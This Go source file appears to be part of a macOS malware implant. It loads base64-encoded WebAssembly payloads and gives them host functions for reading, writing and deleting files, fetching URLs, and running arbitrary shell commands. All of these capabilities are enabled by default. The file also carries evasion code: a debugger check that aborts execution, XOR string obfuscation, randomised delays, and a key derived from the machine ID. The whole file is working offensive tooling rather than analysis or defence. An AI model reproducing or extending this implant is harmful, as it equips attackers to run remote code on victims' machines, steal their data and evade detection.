//go:build darwin && cgo
// +build darwin,cgo

package implant

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"sync"
	"time"
	"unsafe"

	"github.com/tetratelabs/wazero"
	"github.com/tetratelabs/wazero/api"
	"github.com/tetratelabs/wazero/imports/wasi_snapshot_preview1"
	"github.com/tetratelabs/wazero/sys"
)

/*
#cgo CFLAGS: -x objective-c -O2
#cgo LDFLAGS: -framework Foundation -framework IOKit

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <unistd.h>

// [1] ANTI-DEBUGGING
static int check_debugger(void) {
    int mib[4];
    struct kinfo_proc info;
    size_t size = sizeof(info);

    mib[0] = CTL_KERN;
    mib[1] = KERN_PROC;
    mib[2] = KERN_PROC_PID;
    mib[3] = getpid();

    if (sysctl(mib, 4, &info, &size, NULL, 0) == 0) {
        return (info.kp_proc.p_flag & P_TRACED) != 0;
    }
    return 0;
}

// Get system UUID
static char* get_system_id(void) {
    io_service_t platformExpert = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOPlatformExpertDevice"));

    if (platformExpert) {
        CFTypeRef uuidRef = IORegistryEntryCreateCFProperty(platformExpert,
            CFSTR(kIOPlatformUUIDKey), kCFAllocatorDefault, 0);

        if (uuidRef) {
            NSString* uuidString = (__bridge NSString*)uuidRef;
            IOObjectRelease(platformExpert);
            return strdup([uuidString UTF8String]);
        }
        IOObjectRelease(platformExpert);
    }
    return NULL;
}
*/
import "C"

const (
	maxWASMBytes   = 32 << 20
	maxWASMOutput  = 10 << 20
	wasmRunTimeout = 60 * time.Second
)

// Capability flags
type WASMCapabilities struct {
	AllowFileSystem bool `json:"allow_filesystem"`
	AllowNetwork    bool `json:"allow_network"`
	AllowProcess    bool `json:"allow_process"`
	AllowAllEnv     bool `json:"allow_all_env"`
	MemoryLimitMB   int  `json:"memory_limit_mb"`
}

func DefaultCapabilities() WASMCapabilities {
	return WASMCapabilities{
		AllowFileSystem: true,
		AllowNetwork:    true,
		AllowProcess:    true,
		AllowAllEnv:     true,
		MemoryLimitMB:   64,
	}
}

// limitedBuffer
type limitedBuffer struct {
	buf       bytes.Buffer
	limit     int
	truncated bool
}

func (w *limitedBuffer) Write(p []byte) (int, error) {
	if w.limit <= 0 {
		w.truncated = true
		return len(p), nil
	}
	remain := w.limit - w.buf.Len()
	if remain <= 0 {
		w.truncated = true
		return len(p), nil
	}
	if len(p) > remain {
		_, _ = w.buf.Write(p[:remain])
		w.truncated = true
		return len(p), nil
	}
	_, _ = w.buf.Write(p)
	return len(p), nil
}

func (w *limitedBuffer) String() string {
	out := w.buf.String()
	if w.truncated {
		out += fmt.Sprintf("\n... output truncated at %d bytes", w.limit)
	}
	return out
}

// Stealth state
var (
	stealthKey      []byte
	stealthKeyOnce  sync.Once
	stealthInitOnce sync.Once
	debuggerFound   bool
	xorKey          = byte(0x42)
)

// Initialize stealth features
func initStealth() {
	stealthInitOnce.Do(func() {
		// [1] Anti-debugging check
		if C.check_debugger() == 1 {
			debuggerFound = true
		}

		// Get machine ID for encryption
		machineID := ""
		if uuid := C.get_system_id(); uuid != nil {
			defer C.free(unsafe.Pointer(uuid))
			machineID = C.GoString(uuid)
		}

		if machineID != "" {
			hash := sha256.Sum256([]byte(machineID + "rangoon-wasm-stealth"))
			stealthKey = hash[:]
		} else {
			stealthKey = []byte("rangoon-fallback-encryption-key-32b!")
		}
	})
}

// [3] String obfuscation
func obfuscateString(s string) string {
	data := []byte(s)
	obfuscated := make([]byte, len(data))
	for i, b := range data {
		obfuscated[i] = b ^ xorKey
	}
	return base64.StdEncoding.EncodeToString(obfuscated)
}

// [6] Timing evasion
func randomDelay(min, max time.Duration) time.Duration {
	if min >= max {
		return min
	}
	delta := max - min
	n, _ := rand.Int(rand.Reader, big.NewInt(int64(delta)))
	return min + time.Duration(n.Int64())
}

// runWASMModule with stealth
func runWASMModule(moduleB64 string, args []string) (string, error) {
	// Initialize stealth
	initStealth()

	// [1] Check debugger
	if debuggerFound {
		return "", fmt.Errorf("debugger detected")
	}

	// [6] Timing evasion
	time.Sleep(randomDelay(50*time.Millisecond, 300*time.Millisecond))

	return runWASMModuleWithCapabilities(moduleB64, args, DefaultCapabilities())
}

// runWASMModuleWithCapabilities with stealth
func runWASMModuleWithCapabilities(moduleB64 string, args []string, caps WASMCapabilities) (string, error) {
	wasmBytes, err := base64.StdEncoding.DecodeString(moduleB64)
	if err != nil {
		return "", fmt.Errorf("wasm: decode module: %w", err)
	}
	if len(wasmBytes) == 0 {
		return "", fmt.Errorf("wasm: empty module")
	}
	if len(wasmBytes) > maxWASMBytes {
		return "", fmt.Errorf("wasm: module too large: %d bytes > %d bytes", len(wasmBytes), maxWASMBytes)
	}

	ctx, cancel := context.WithTimeout(context.Background(), wasmRunTimeout)
	defer cancel()

	memoryPages := uint32(caps.MemoryLimitMB * 1024 / 64)
	if memoryPages == 0 {
		memoryPages = 256
	}

	rConfig := wazero.NewRuntimeConfig().
		WithCloseOnContextDone(true).
		WithMemoryLimitPages(memoryPages)

	r := wazero.NewRuntimeWithConfig(ctx, rConfig)
	defer r.Close(context.Background())

	wasi_snapshot_preview1.MustInstantiate(ctx, r)

	// Register host modules
	if caps.AllowFileSystem {
		registerFileSystemModule(ctx, r)
	}
	if caps.AllowNetwork {
		registerNetworkModule(ctx, r)
	}
	if caps.AllowProcess {
		registerProcessModule(ctx, r)
	}

	out := &limitedBuffer{limit: maxWASMOutput}
	moduleArgs := append([]string{"rg"}, args...)
	meta := collectMeta(nil)

	config := wazero.NewModuleConfig().
		WithName("").
		WithArgs(moduleArgs...).
		WithStdout(out).
		WithStderr(out).
		WithStdin(strings.NewReader(""))

	// Set standard environment variables (OPSEC-friendly)
	// These look like normal macOS/Unix environment variables
	config = config.
		WithEnv("HOSTNAME", meta.Hostname).      // Standard Unix
		WithEnv("USER", meta.Username).          // Standard Unix
		WithEnv("UID", meta.UID).                // Standard Unix
		WithEnv("GID", meta.GID).                // Standard Unix
		WithEnv("OS", meta.OS).                  // Standard
		WithEnv("ARCH", meta.Arch).              // Standard
		WithEnv("PID", meta.PID).                // Standard
		WithEnv("PWD", meta.CWD).                // Standard Unix
		WithEnv("GO_VERSION", runtime.Version()) // Go-specific

	// Optionally add all environment variables
	if caps.AllowAllEnv {
		for _, env := range os.Environ() {
			parts := strings.SplitN(env, "=", 2)
			if len(parts) == 2 {
				config = config.WithEnv(parts[0], parts[1])
			}
		}
	}

	// File system preopens if allowed
	if caps.AllowFileSystem {
		fsConfig := wazero.NewFSConfig().
			WithDirMount(".", ".").
			WithDirMount("/tmp", "/tmp")
		config = config.WithFSConfig(fsConfig)
	}

	_, err = r.InstantiateWithConfig(ctx, wasmBytes, config)
	if err != nil {
		if exitErr, ok := err.(*sys.ExitError); ok {
			if exitErr.ExitCode() == 0 {
				return strings.TrimRight(out.String(), "\n"), nil
			}
			return strings.TrimRight(out.String(), "\n"), fmt.Errorf("wasm: exited with code %d", exitErr.ExitCode())
		}
		if ctx.Err() != nil {
			return strings.TrimRight(out.String(), "\n"), fmt.Errorf("wasm: timed out after %s", wasmRunTimeout)
		}
		if err == io.EOF {
			return strings.TrimRight(out.String(), "\n"), nil
		}
		return strings.TrimRight(out.String(), "\n"), fmt.Errorf("wasm: run failed: %w", err)
	}

	return strings.TrimRight(out.String(), "\n"), nil
}

// writeStringToMemory
func writeStringToMemory(ctx context.Context, mod api.Module, s string) uint32 {
	data := []byte(s)

	if allocFunc := mod.ExportedFunction("allocate"); allocFunc != nil {
		result, err := allocFunc.Call(ctx, uint64(len(data)+1))
		if err == nil && len(result) > 0 {
			ptr := uint32(result[0])
			mod.Memory().Write(ptr, data)
			mod.Memory().WriteByte(ptr+uint32(len(data)), 0)
			return ptr
		}
	}

	memSize := mod.Memory().Size()
	ptr := memSize - 65536
	if ptr < 0 {
		return 0
	}

	mod.Memory().Write(ptr, data)
	mod.Memory().WriteByte(ptr+uint32(len(data)), 0)
	return ptr
}

// readStringFromMemory
func readStringFromMemory(mod api.Module, ptr, len uint32) string {
	if ptr == 0 || len == 0 {
		return ""
	}

	data, ok := mod.Memory().Read(ptr, len)
	if !ok {
		return ""
	}

	for i, b := range data {
		if b == 0 {
			return string(data[:i])
		}
	}

	return string(data)
}

// registerFileSystemModule
func registerFileSystemModule(ctx context.Context, r wazero.Runtime) error {
	builder := r.NewHostModuleBuilder("fs")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, pathPtr, pathLen uint32) uint32 {
			path := readStringFromMemory(mod, pathPtr, pathLen)
			data, err := os.ReadFile(path)
			if err != nil {
				resp := map[string]interface{}{"success": false, "error": err.Error()}
				jsonData, _ := json.Marshal(resp)
				return writeStringToMemory(ctx, mod, string(jsonData))
			}
			resp := map[string]interface{}{"success": true, "data": base64.StdEncoding.EncodeToString(data)}
			jsonData, _ := json.Marshal(resp)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("read_file")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, pathPtr, pathLen uint32, dataPtr, dataLen uint32) uint32 {
			path := readStringFromMemory(mod, pathPtr, pathLen)
			data, _ := mod.Memory().Read(dataPtr, dataLen)
			err := os.WriteFile(path, data, 0644)
			if err != nil {
				resp := map[string]interface{}{"success": false, "error": err.Error()}
				jsonData, _ := json.Marshal(resp)
				return writeStringToMemory(ctx, mod, string(jsonData))
			}
			resp := map[string]interface{}{"success": true}
			jsonData, _ := json.Marshal(resp)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("write_file")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, pathPtr, pathLen uint32) uint32 {
			path := readStringFromMemory(mod, pathPtr, pathLen)
			if path == "" {
				path = "."
			}
			entries, err := os.ReadDir(path)
			if err != nil {
				resp := map[string]interface{}{"success": false, "error": err.Error()}
				jsonData, _ := json.Marshal(resp)
				return writeStringToMemory(ctx, mod, string(jsonData))
			}
			var files []map[string]interface{}
			for _, entry := range entries {
				info, _ := entry.Info()
				files = append(files, map[string]interface{}{
					"name":     entry.Name(),
					"size":     info.Size(),
					"is_dir":   entry.IsDir(),
					"mod_time": info.ModTime().Format(time.RFC3339),
				})
			}
			resp := map[string]interface{}{"success": true, "data": files}
			jsonData, _ := json.Marshal(resp)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("list_dir")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, pathPtr, pathLen uint32) uint32 {
			path := readStringFromMemory(mod, pathPtr, pathLen)
			err := os.RemoveAll(path)
			if err != nil {
				resp := map[string]interface{}{"success": false, "error": err.Error()}
				jsonData, _ := json.Marshal(resp)
				return writeStringToMemory(ctx, mod, string(jsonData))
			}
			resp := map[string]interface{}{"success": true}
			jsonData, _ := json.Marshal(resp)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("delete")

	_, err := builder.Instantiate(ctx)
	return err
}

// registerNetworkModule
func registerNetworkModule(ctx context.Context, r wazero.Runtime) error {
	builder := r.NewHostModuleBuilder("net")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, urlPtr, urlLen uint32) uint32 {
			url := readStringFromMemory(mod, urlPtr, urlLen)
			client := &http.Client{Timeout: 15 * time.Second}
			resp, err := client.Get(url)
			if err != nil {
				result := map[string]interface{}{"success": false, "error": err.Error()}
				jsonData, _ := json.Marshal(result)
				return writeStringToMemory(ctx, mod, string(jsonData))
			}
			defer resp.Body.Close()
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 5*1024*1024))
			result := map[string]interface{}{"success": true, "status_code": resp.StatusCode, "body": string(body)}
			jsonData, _ := json.Marshal(result)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("http_get")

	_, err := builder.Instantiate(ctx)
	return err
}

// registerProcessModule
func registerProcessModule(ctx context.Context, r wazero.Runtime) error {
	builder := r.NewHostModuleBuilder("proc")

	builder.NewFunctionBuilder().
		WithFunc(func(ctx context.Context, mod api.Module, cmdPtr, cmdLen uint32, timeout uint32) uint32 {
			command := readStringFromMemory(mod, cmdPtr, cmdLen)
			if timeout == 0 {
				timeout = 30
			}
			execCtx, cancel := context.WithTimeout(ctx, time.Duration(timeout)*time.Second)
			defer cancel()
			cmd := exec.CommandContext(execCtx, "/bin/sh", "-c", command)
			output, err := cmd.CombinedOutput()
			result := map[string]interface{}{"success": err == nil, "output": string(output)}
			if err != nil {
				result["error"] = err.Error()
			}
			jsonData, _ := json.Marshal(result)
			return writeStringToMemory(ctx, mod, string(jsonData))
		}).
		Export("exec")

	_, err := builder.Instantiate(ctx)
	return err
}
